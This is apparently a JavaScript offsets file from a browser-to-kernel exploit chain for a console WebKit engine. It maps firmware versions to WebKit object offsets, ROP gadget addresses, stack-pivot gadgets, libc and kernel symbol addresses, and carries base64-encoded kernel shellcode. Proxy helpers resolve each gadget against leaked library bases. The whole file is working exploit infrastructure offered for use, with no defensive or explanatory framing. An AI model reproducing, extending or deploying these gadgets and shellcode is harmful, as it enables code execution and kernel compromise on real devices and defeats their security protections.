const constants_cache = new Map();
const constants_map = {
  6: {
    0: {
      wk_CSSFontFace_sizeof: 0x128,
      wk_CSSFontFace_m_families: 0x10,
      wk_CSSFontFace_m_featureSettings_m_buffer: 0x28,
      wk_CSSFontFace_m_featureSettings_m_size: 0x30,
      wk_CSSFontFace_m_featureSettings_m_capacity: 0x34,
      wk_CSSFontFace_m_clients: 0xe8,
      wk_CSSFontFace_m_wrapper: 0x100,
      wk_CSSFontFace_m_status: 0x120,
      wk_CSSFontFace_m_thread: 0xb0,
      wk_CSSFontFace_m_function: 0xb8,
      wk_CSSFontFace_vtable: 0x223e480,
      wk_FontFace_m_backing: 0x18,
      wk_TypedArray_flags: 0x1c,
      wk_ArrayBuffer_m_contents_m_data: 0x28,
      wk_ArrayBuffer_m_contents_m_sizeInBytes: 0x30,
      wk_JSFunction_m_function: 0x38,
      wk_g_JSArrayBufferPoison: 0x2337a10,
      wk_g_JSFunctionPoison: 0x23379d8,
      wk_g_NativeCodePoison: 0x23379c8,
      wk_JSGlobalObject_m_vm_topEntryFrame: 0x9F58, //temp

      store_view_size: 0x128,
      store_view_entry: 0x120,
      marker_storage: 0x50,
      pivot_view_sp: 0x10,
      lc_getcontext: 0x2F758,

      wk_ADD_RAX_RCX_RET: 0xc3f62,
      wk_MOV_QWORD_PTR_RDI_RSI_RET: 0x34ef0,
      lc_MOV_RSP_PTR_RDI_38_POP_RDI_RET: 0x33c92,
      wk_RET: 0x3c,
      wk_LEAVE_RET: 0x3798b,
      wk_POP_R8_RET: 0x79211,
      wk_POP_R9_RET: 0xcdb41,
      wk_POP_R10_RET: 0xce57d1,
      wk_POP_R11_RET: 0x0, // missing
      wk_POP_R12_RET: 0xd8c49c,
      wk_POP_R13_RET: 0x17187eb,
      wk_POP_R14_RET: 0x756ca,
      wk_POP_R15_RET: 0x24ce6d,
      wk_POP_RAX_RET: 0x75bdf,
      wk_POP_RBP_RET: 0x0b6,
      wk_POP_RBX_RET: 0x77759,
      wk_POP_RCX_RET: 0x348d3,
      wk_POP_RDI_RET: 0x24ce6e,
      wk_POP_RDX_RET: 0x201fd,
      wk_POP_RSI_RET: 0x756cb,
      wk_POP_RSP_RET: 0x75d9a,
      wk_PUSH_RAX_POP_RBP_RET: 0x33304c,
      wk_MOV_QWORD_PTR_RDI_RAX_RET: 0x1fb49,
      wk_MOV_RAX_QWORD_PTR_RDI_RET: 0x226720,
      wk_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX: 0x4fa07, // temp
      wk_PUSH_RDI_POP_RSP_RET: 0x108b9c2,
      wk_MOV_RDI_QWORD_PTR_RAX_10_JMP_QWORD_PTR_RAX_8: 0x1874103,
      wk_MOV_RDI_RDI_30_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_120: 0x1138104,
      wk_POP_RAX_MOV_RAX_QWORD_PTR_RDI_JMP_QWORD_PTR_RAX_18: 0x12a0db3,
      wk_PUSH_RBP_MOV_RBP_RSP_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_10: 0x184bc,
      wk_MOV_RDI_QWORD_PTR_RAX_8_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_20: 0x599023,
      wk_MOV_RAX_QWORD_PTR_RDI_8_MOV_RCX_QWORD_PTR_RDI_10_MOV_QWORD_PTR_RCX_2238_RAX_RET: 0x15a5580,
      wk_PUSH_RBX_JMP_QWORD_PTR_RAX: 0x1e0fe16, // temp
      wk_PUSH_RBP_JMP_QWORD_PTR_RAX: 0x1aa05c6,
      wk_PUSH_RAX_JMP_QWORD_PTR_RBX: 0x1c3c586,
      wk_PUSH_QWORD_PTR_RBX_JMP_QWORD_PTR_RAX: 0x1b37dc7,
      wk_expm1_builtin: 0xca2000,
      wk___imp___error: 0x2326aa0,
      wk___imp_strerror: 0x2326bf8,
      wk_pthread_create: 0x31b8,
      wk_pthread_join: 0x31E8,
      lk__error: 0x16490,
      lc_strerror: 0x42910,

      k_shellcode: "uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC4kOn//77rAAAAv+sAAABBuOsEAABBuZDp//9IgcIJ7wMAxoHdCgAA68aBTUYRAOvGgZFGEQDrxoENRxEA68aBUUcRAOvGgf1IEQDrxoGtTREA68aBfU4RAOvHgZAEAAAAAAAAZomBxgQAAGaJsb0EAABmibm5BAAAxoHtkAIA62ZEiYFYIjUAZkSJiVr2JwDHgRCoAQBIMcDDxoFtAiQAN8aBcAIkADfHgVC3EQECAAAASImRWLcRAceBfLcRAQEAAAAPIMBIDQAAAQAPIsAxwMM=",
      k_sysent_661: 0x1123130,
      k_jmp_qword_ptr_rsi: 0x3f0c9,
      k_evf_cv_desc: 0x7c8971,
      k_kl_lock: 0x27ADB0,
    },
    0x20: {
      wk_POP_R10_RET: 0xce57e1,
      wk_POP_R12_RET: 0xd8c4ac,
      wk_POP_R13_RET: 0x19b7b1a,
      wk_POP_R15_RET: 0x24ce8d,
      wk_POP_RDI_RET: 0x9e67d,
      wk_POP_RDX_RET: 0x2516b2,
      wk_PUSH_RAX_POP_RBP_RET: 0x33306c,
      wk_MOV_RAX_QWORD_PTR_RDI_RET: 0x226740,
      wk_MOV_RDI_QWORD_PTR_RAX_10_JMP_QWORD_PTR_RAX_8: 0x1873923,
      wk_MOV_RDI_RDI_30_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_120: 0x1138114,
      wk_POP_RAX_MOV_RAX_QWORD_PTR_RDI_JMP_QWORD_PTR_RAX_18: 0x12a0dc3,
      wk_MOV_RDI_QWORD_PTR_RAX_8_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_20: 0x599033,
      wk_MOV_RAX_QWORD_PTR_RDI_8_MOV_RCX_QWORD_PTR_RDI_10_MOV_QWORD_PTR_RCX_2238_RAX_RET: 0x15a55a0,
      wk_PUSH_RBP_JMP_QWORD_PTR_RAX: 0x1d6f985,

      wk_expm1_builtin: 0xca2010,

      k_shellcode: "uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC4kOn//77rAAAAv+sAAABBuOsEAABBuZDp//9IgcKuvAIAxoHdCgAA68aBTUYRAOvGgZFGEQDrxoENRxEA68aBUUcRAOvGgf1IEQDrxoGtTREA68aBfU4RAOvHgZAEAAAAAAAAZomBxgQAAGaJsb0EAABmibm5BAAAxoHtkAIA62ZEiYF4IjUAZkSJiXr2JwDHgRCoAQBIMcDDxoFtAiQAN8aBcAIkADfHgVD3EQECAAAASImRWPcRAceBfPcRAQEAAAAPIMBIDQAAAQAPIsAxwMM=",
      k_sysent_661: 0x1127130,
      k_jmp_qword_ptr_rsi: 0x2be6e,
      k_evf_cv_desc: 0x7c8e31,
      k_kl_lock: 0x27ADD0,
    },
    0x50: {
      wk_CSSFontFace_sizeof: 0x120,
      wk_CSSFontFace_m_clients: 0xe0,
      wk_CSSFontFace_m_wrapper: 0xf8,
      wk_CSSFontFace_m_status: 0x118,
      wk_CSSFontFace_vtable: 0x247E3C0,
      wk_g_JSArrayBufferPoison: 0x260FA10,
      wk_g_JSFunctionPoison: 0x260F9D8,
      wk_g_NativeCodePoison: 0x260F9C8,
      wk_JSGlobalObject_m_vm_topEntryFrame: 0x9D48, //temp

      pivot_view_sp: 0x18,

      lc_getcontext: 0x2EE98,
      wk_ADD_RAX_RCX_RET: 0x929bf,
      wk_MOV_QWORD_PTR_RDI_RSI_RET: 0x35a60,
      wk_PUSH_QWORD_PTR_RBX_JMP_QWORD_PTR_RAX: 0x199f584,
      lc_MOV_RSP_PTR_RDI_38_POP_RDI_RET: 0x333a2,
      wk_ADD_RAX_RDI_RET: 0xfd644b,
      wk_LEAVE_RET: 0x12aae7,
      wk_POP_R8_RET: 0x33212,
      wk_POP_R9_RET: 0x5c2701,
      wk_POP_R10_RET: 0x93e691,
      wk_POP_R11_RET: 0x5d761,
      wk_POP_R12_RET: 0x763180,
      wk_POP_R13_RET: 0x19b6dfa,
      wk_POP_R14_RET: 0x3d0fd,
      wk_POP_R15_RET: 0x251551,
      wk_POP_RAX_RET: 0x33213,
      wk_POP_RBX_RET: 0x5d762,
      wk_POP_RCX_RET: 0x26a5b,
      wk_POP_RDI_RET: 0x251552,
      wk_POP_RDX_RET: 0x3a9092,
      wk_POP_RSI_RET: 0x3d0fe,
      wk_POP_RSP_RET: 0x14fe7,
      wk_PUSH_RAX_POP_RBP_RET: 0x335bbc,
      wk_PUSH_RDX_POP_RSP_RET: 0xbac0b9,
      wk_MOV_QWORD_PTR_RDI_RAX_RET: 0x206d9,
      wk_MOV_RAX_QWORD_PTR_RDI_RET: 0x22b7b0,
      wk_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX: 0x50a47, // temp
      wk_MOV_RDX_QWORD_PTR_RAX_18_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_10: 0x16dcdce,
      wk_MOV_RDI_RDI_30_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_120: 0x1138714,
      wk_POP_RAX_MOV_RAX_QWORD_PTR_RDI_JMP_QWORD_PTR_RAX_18: 0x12a3ea3,
      wk_PUSH_RBP_MOV_RBP_RSP_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_10: 0x1820c,
      wk_MOV_RDI_QWORD_PTR_RAX_8_MOV_RAX_QWORD_PTR_RDI_CALL_QWORD_PTR_RAX_20: 0x59e6c3,
      wk_MOV_RAX_QWORD_PTR_RDI_8_MOV_RCX_QWORD_PTR_RDI_10_MOV_QWORD_PTR_RCX_21d8_RAX_RET: 0x15a72b0,
      wk_PUSH_RBX_JMP_QWORD_PTR_RAX: 0x21d649e, // temp
      wk_PUSH_RBP_JMP_QWORD_PTR_RAX: 0x21d6e3e,
      wk_PUSH_RAX_JMP_QWORD_PTR_RBX: 0x1c610ee,

      wk_expm1_builtin: 0xca59e0,
      wk___imp___error: 0x2566888,
      wk___imp_strerror: 0x25669e0,
      wk_pthread_create: 0x30c8,
      lk__error: 0x163c0,
      lc_strerror: 0x42030,
      wk_ArrayBuffer_m_contents_m_data: 0x20,
      wk_ArrayBuffer_m_contents_m_sizeInBytes: 0x28,

      k_shellcode: "uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wAAAL7rAAAAv5Dp//9BuOsAAABmiYEOxWMAQbnrAAAAQbrrBAAAQbuQ6f//uJDp//9IgcJNoxUAxoHNCgAA68aBTRE8AOvGgZERPADrxoENEjwA68aBURI8AOvGgf0TPADrxoGtGDwA68aBfRk8AOtmibEPzmMAx4GQBAAAAAAAAGaJucYEAABmRImBvQQAAGZEiYm5BAAAxoEnuxAA62ZEiZEIGkUAZkSJmR6AHQBmiYGqhR0Ax4Egn0EASDHAw8aBerUKADfGgX21CgA3x4EQ0hEBAgAAAEiJkRjSEQHHgTzSEQEBAAAADyDASA0AAAEADyLAMcDD",
      k_sysent_661: 0x1124bf0,
      k_jmp_qword_ptr_rsi: 0x15a50d,
      k_evf_cv_desc: 0x7c6019,
      k_kl_lock: 0x185100,
    },
    0x51: {
      k_evf_cv_desc: 0x7c6099,
    },
    0x70: {
      k_shellcode: "uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wAAAL7rAAAAv5Dp//9BuOsAAABmiYHOyGMAQbnrAAAAQbrrBAAAQbuQ6f//uJDp//9IgcJdzwkAxoHNCgAA68aB/RQ8AOvGgUEVPADrxoG9FTwA68aBARY8AOvGga0XPADrxoFdHDwA68aBLR08AOtmibHP0WMAx4GQBAAAAAAAAGaJucYEAABmRImBvQQAAGZEiYm5BAAAxoHXvhAA62ZEiZG4HUUAZkSJmc6DHQBmiYFaiR0Ax4HQokEASDHAw8aBerUKADfGgX21CgA3x4EQ4hEBAgAAAEiJkRjiEQHHgTziEQEBAAAADyDASA0AAAEADyLAMcDD",
      k_sysent_661: 0x1125bf0,
      k_jmp_qword_ptr_rsi: 0x9d11d,
      k_evf_cv_desc: 0x7c7829,
      k_kl_lock: 0x1854B0,
      wk_MOV_RDI_QWORD_PTR_RAX_10_JMP_QWORD_PTR_RAX_8: 0x1812133,
    },
  },
};

const constants = new Proxy(constants_map, {
  get(target, prop) {
    if (constants_cache.has(prop)) {
      return constants_cache.get(prop);
    }

    for (let major = version.major; major >= 0; major--) {
      if (major in target) {
        for (let minor = major === version.major ? version.minor : 0xff; minor >= 0; minor--) {
          if (minor in target[major] && prop in target[major][minor]) {
            const value = target[major][minor][prop];
            if (value === null) {
              throw new Error(`${prop} offset is not supported for ${version}`);
            }

            constants_cache.set(prop, value);
            return value;
          }
        }
      }
    }

    throw new Error(`${version} has no ${prop} !!`);
  },
});

const webkit_gadgets = new Proxy(constants, {
  get(target, prop) {
    return webkit_base.add(target[`wk_${prop}`]);
  },
});

const libc_gadgets = new Proxy(constants, {
  get(target, prop) {
    return libc_base.add(target[`lc_${prop}`]);
  },
});
